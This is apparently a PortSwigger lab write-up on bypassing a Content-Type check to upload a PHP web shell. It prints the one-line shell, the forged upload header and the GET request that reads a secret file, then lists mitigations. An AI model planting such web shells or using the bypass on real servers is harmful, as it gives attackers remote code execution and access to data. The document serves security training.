# 08 — File Upload: Web Shell via Extension Bypass

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Lab** | Web shell upload via Content-Type restriction bypass |
| **Category** | File Upload Vulnerabilities |
| **Difficulty** | 🟡 Practitioner |
| **OWASP** | A04:2021 — Insecure Design |
| **Date** | May 2026 |

---

## What This Lab Teaches

File upload vulnerabilities occur when an application allows users to upload files without properly validating their content or type. If the server validates file type based only on the `Content-Type` header (which is client-controlled), an attacker can bypass it to upload and execute a web shell.

---

## Lab Overview

The application has a profile picture upload feature. The server checks the `Content-Type` header of the uploaded file — but does not validate the actual file contents or extension server-side.

**Goal:** Upload a PHP web shell and use it to read `/home/carlos/secret`.

---

## Reconnaissance

1. Logged in as `wiener` / `peter`
2. Uploaded a legitimate `.jpg` image as profile picture
3. Intercepted the request in Burp Suite — observed `Content-Type: image/jpeg`
4. Attempted uploading a `.php` file directly — rejected with "Only image files allowed"
5. Captured the rejection request and noted only `Content-Type` was being validated

---

## Exploitation

### Step 1 — Create a PHP web shell
```php
<?php echo system($_GET['cmd']); ?>
```
Saved as `shell.php`

### Step 2 — Bypass Content-Type validation
Uploaded `shell.php` but **changed the Content-Type header** in Burp Repeater:
```
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/jpeg
```

The server accepted the file because `Content-Type: image/jpeg` passed validation — despite the actual file being PHP code.

### Step 3 — Execute the web shell
The file was stored at `/files/avatars/shell.php`. Sent a GET request:
```
GET /files/avatars/shell.php?cmd=cat+/home/carlos/secret
```

Response returned the contents of `/home/carlos/secret` — lab solved ✅

---

## Why This Is Dangerous

A web shell gives an attacker **remote code execution** on the server — they can:
- Read any file the web server has access to
- Execute system commands
- Establish a reverse shell for persistent access
- Pivot to internal network resources

---

## Proper File Upload Validation

| Validation Layer | Description |
|---|---|
| **Allowlist extensions** | Only accept `.jpg`, `.png`, `.gif` — reject everything else |
| **Validate magic bytes** | Check the actual file header bytes, not the Content-Type header |
| **Rename uploaded files** | Never use the original filename — generate a random UUID |
| **Store outside webroot** | Files stored outside the web root cannot be executed via URL |
| **Disable execution** | Configure the upload directory with `noexec` — PHP/scripts cannot run there |

---

## Key Takeaway

> Never trust client-supplied Content-Type headers for security decisions. Validate file type using magic bytes (file signature), enforce strict extension allowlists, and ensure uploaded files are never executable.

---

## References
- [PortSwigger — File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
- [OWASP — Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
